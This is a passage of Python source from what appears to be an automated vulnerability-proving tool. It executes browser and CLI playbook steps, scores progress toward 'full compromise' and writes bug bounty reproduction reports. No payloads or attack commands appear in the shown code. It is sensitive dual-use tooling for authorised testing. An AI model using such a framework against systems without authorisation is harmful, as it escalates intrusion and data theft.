            if step.screenshot and (success or SCREENSHOT_ON_SUCCESS):
                try:
                    raw = await page.screenshot(type="png")
                    import base64
                    screenshot_data = base64.b64encode(raw).decode("ascii")
                except Exception as ss_err:
                    logger.warning("Screenshot capture failed: %s", ss_err)

            evidence = EvidenceItem(
                evidence_type="request_response",
                description=step.description,
                content=output,
            ) if output else None

            return StepResult(
                success=success,
                output=output,
                evidence=evidence,
                screenshot_data=screenshot_data,
            )

        except Exception as exc:
            logger.error("Browser step failed: %s", exc)
            return StepResult(
                success=False,
                error=f"Browser error: {exc}",
            )

    async def _execute_cli_step(
        self,
        step: PlaybookStep,
        rendered_command: str,
        cli_executor: Any,
    ) -> StepResult:
        """Execute a CLI-based playbook step."""
        if cli_executor is None:
            return StepResult(
                success=False,
                error="No cli_executor provided for CLI step",
            )

        try:
            if hasattr(cli_executor, "execute"):
                output = await cli_executor.execute(
                    rendered_command, timeout=step.timeout_sec,
                )
            elif callable(cli_executor):
                output = await cli_executor(rendered_command, timeout=step.timeout_sec)
            else:
                return StepResult(
                    success=False,
                    error=f"cli_executor has no execute method and is not callable",
                )

            if not isinstance(output, str):
                output = str(output)

            # Truncate oversized output
            if len(output) > MAX_EVIDENCE_SIZE_BYTES:
                output = output[:MAX_EVIDENCE_SIZE_BYTES] + "\n... [truncated]"

            success = self._check_success_indicators(output, step.success_indicators)

            evidence = EvidenceItem(
                evidence_type="command_output",
                description=step.description,
                content=output,
            )

            return StepResult(
                success=success,
                output=output,
                evidence=evidence,
            )

        except TimeoutError:
            return StepResult(
                success=False,
                error=f"CLI step timed out after {step.timeout_sec}s",
            )
        except Exception as exc:
            logger.error("CLI step failed: %s", exc)
            return StepResult(
                success=False,
                error=f"CLI error: {exc}",
            )

    def _execute_script_step(
        self,
        step: PlaybookStep,
        rendered_script: str,
        finding: Dict[str, Any],
    ) -> StepResult:
        """
        Execute a script/analysis step (local logic, no external calls).

        Script steps are used for data comparison, report generation, and
        other analysis that does not require browser or CLI access.
        """
        try:
            # Script steps are primarily analytical — the rendered template
            # describes what to verify. We check if the finding dict contains
            # sufficient evidence to satisfy the success indicators.
            context_str = str(finding)
            combined = f"{rendered_script}\n{context_str}"
            success = self._check_success_indicators(combined, step.success_indicators)

            evidence = EvidenceItem(
                evidence_type="extracted_data",
                description=step.description,
                content=rendered_script,
            )

            return StepResult(
                success=success,
                output=rendered_script,
                evidence=evidence,
            )

        except Exception as exc:
            return StepResult(
                success=False,
                error=f"Script error: {exc}",
            )

    # ------------------------------------------------------------------
    # Helpers
    # ------------------------------------------------------------------

    def _render_template(self, template: str, finding: Dict[str, Any]) -> str:
        """
        Render a playbook step template with values from the finding dict.

        Uses str.format_map with a defaulting dict so missing keys produce
        empty strings with a warning rather than raising KeyError.
        """

        class DefaultDict(dict):
            def __missing__(self, key):
                logger.debug(
                    "Template placeholder {%s} not found in finding context", key,
                )
                return f"{{{key}}}"  # Leave placeholder intact

        flat = self._flatten_finding(finding)
        flat["run_id"] = self.run_id
        flat["agent_id"] = self.agent_id

        try:
            return template.format_map(DefaultDict(flat))
        except (ValueError, IndexError) as exc:
            logger.warning("Template rendering error: %s", exc)
            return template

    @staticmethod
    def _flatten_finding(finding: Dict[str, Any]) -> Dict[str, str]:
        """
        Flatten a nested finding dict into string key-value pairs suitable
        for template substitution.
        """
        flat: Dict[str, str] = {}
        for key, value in finding.items():
            if isinstance(value, dict):
                for sub_key, sub_value in value.items():
                    flat[f"{key}_{sub_key}"] = str(sub_value)
            elif isinstance(value, list):
                flat[key] = ", ".join(str(v) for v in value)
            else:
                flat[key] = str(value)
        return flat

    @staticmethod
    def _check_success_indicators(output: str, indicators: List[str]) -> bool:
        """
        Check if any of the success indicator regex patterns match the output.

        Returns True if at least one indicator matches.
        """
        if not indicators:
            # No indicators means step is always "successful" if it ran
            return True
        if not output:
            return False

        for pattern in indicators:
            try:
                if re.search(pattern, output, re.IGNORECASE | re.MULTILINE):
                    return True
            except re.error as exc:
                logger.warning("Invalid regex pattern '%s': %s", pattern, exc)
                continue

        return False

    @staticmethod
    def _compute_impact_level(
        step_idx: int,
        total_steps: int,
        playbook: ImpactPlaybook,
    ) -> ImpactLevel:
        """
        Compute the impact level based on how far through the playbook we've progressed.

        First 25% of steps → CONFIRMED
        25-50% → CONFIRMED
        50-75% → DATA_EXTRACTED
        75-100% → FULL_COMPROMISE (capped by playbook.max_impact_level)
        """
        if total_steps <= 0:
            return ImpactLevel.DETECTION

        progress = (step_idx + 1) / total_steps

        if progress <= 0.25:
            level = ImpactLevel.CONFIRMED
        elif progress <= 0.50:
            level = ImpactLevel.CONFIRMED
        elif progress <= 0.75:
            level = ImpactLevel.DATA_EXTRACTED
        else:
            level = ImpactLevel.FULL_COMPROMISE

        # Cap at playbook's declared maximum
        max_rank = IMPACT_LEVEL_RANK.get(playbook.max_impact_level, 3)
        level_rank = IMPACT_LEVEL_RANK.get(level, 0)
        if level_rank > max_rank:
            level = playbook.max_impact_level

        # Floor at playbook's declared minimum
        min_rank = IMPACT_LEVEL_RANK.get(playbook.min_impact_level, 1)
        if level_rank < min_rank:
            level = playbook.min_impact_level

        return level

    # ------------------------------------------------------------------
    # Report generation
    # ------------------------------------------------------------------

    def generate_reproduction_report(self, proof: ImpactProof) -> str:
        """
        Generate a markdown-formatted reproduction report for a completed proof.

        Suitable for inclusion in bug bounty submissions or internal findings.
        """
        lines: List[str] = []
        lines.append(f"# Impact Proof Report: {proof.vuln_class}")
        lines.append("")
        lines.append(f"**Impact Level:** {proof.impact_level}")
        lines.append(f"**Severity Estimate:** {proof.severity_estimate}")
        lines.append(f"**Playbook:** {proof.playbook_used or 'N/A'}")
        lines.append(
            f"**Steps Completed:** {proof.steps_completed}/{proof.steps_total}"
        )
        lines.append(f"**Duration:** {proof.duration_sec:.1f}s")
        lines.append(f"**Run ID:** {self.run_id}")
        lines.append(f"**Agent ID:** {self.agent_id}")
        lines.append("")

        if proof.error:
            lines.append("## Errors")
            lines.append("")
            lines.append(f"> {proof.error}")
            lines.append("")

        # Reproduction steps
        lines.append("## Reproduction Steps")
        lines.append("")
        for idx, step in enumerate(proof.reproduction_steps, 1):
            lines.append(f"{idx}. {step}")
        lines.append("")

        # Evidence
        if proof.evidence:
            lines.append("## Evidence")
            lines.append("")
            for idx, item in enumerate(proof.evidence, 1):
                lines.append(f"### Evidence {idx}: {item.description}")
                lines.append(f"**Type:** {item.evidence_type}")
                lines.append(f"**Timestamp:** {time.strftime('%Y-%m-%d %H:%M:%S UTC', time.gmtime(item.timestamp))}")
                lines.append("")
                if item.evidence_type == "screenshot":
                    lines.append(f"*[Screenshot data: {len(item.content)} bytes base64]*")
                else:
                    lines.append("```")
                    lines.append(item.truncated_content(max_bytes=4096))
                    lines.append("```")
                lines.append("")

        # Summary
        lines.append("## Summary")
        lines.append("")
        if proof.impact_level == ImpactLevel.FULL_COMPROMISE.value:
            lines.append(
                f"Full compromise demonstrated for {proof.vuln_class}. "
                "The vulnerability allows an attacker to achieve complete control "
                "over the affected component."
            )
        elif proof.impact_level == ImpactLevel.DATA_EXTRACTED.value:
            lines.append(
                f"Data extraction confirmed for {proof.vuln_class}. "
                "The vulnerability allows an attacker to access sensitive data "
                "belonging to other users or the system."
            )
        elif proof.impact_level == ImpactLevel.CONFIRMED.value:
            lines.append(
                f"Vulnerability confirmed for {proof.vuln_class}. "
                "The issue is exploitable but full impact was not demonstrated "
                "during this proof attempt."
            )
        else:
            lines.append(
                f"Detection only for {proof.vuln_class}. "
                "The issue was identified but could not be confirmed as exploitable."
            )

        lines.append("")
        lines.append("---")
        lines.append(
            f"*Generated by VEXT ImpactProver at "
            f"{time.strftime('%Y-%m-%d %H:%M:%S UTC', time.gmtime())}*"
        )

        return "\n".join(lines)

    # ------------------------------------------------------------------
    # Introspection
    # ------------------------------------------------------------------

    @property
    def proof_history(self) -> List[ImpactProof]:
        """Return all proofs generated by this prover instance."""
        return list(self._proof_history)

    @property
    def supported_vuln_classes(self) -> List[str]:
        """Return the list of vulnerability classes with registered playbooks."""
        # Deduplicate by resolving aliases
        seen = set()
        classes = []
        for key in _PLAYBOOK_BUILDERS:
            canonical = _normalize_vuln_class(key)
            if canonical not in seen:
                seen.add(canonical)
                classes.append(canonical)
        return sorted(classes)

    def get_stats(self) -> Dict[str, Any]:
        """Return statistics about proving activity."""
        total = len(self._proof_history)
        if total == 0:
            return {
                "total_proofs": 0,
                "by_impact_level": {},
                "by_vuln_class": {},
                "avg_duration_sec": 0.0,
            }

        by_impact: Dict[str, int] = {}
        by_class: Dict[str, int] = {}
        total_duration = 0.0

        for p in self._proof_history:
            by_impact[p.impact_level] = by_impact.get(p.impact_level, 0) + 1
            by_class[p.vuln_class] = by_class.get(p.vuln_class, 0) + 1
            total_duration += p.duration_sec

        return {
            "total_proofs": total,
            "by_impact_level": by_impact,
            "by_vuln_class": by_class,
            "avg_duration_sec": total_duration / total,
        }
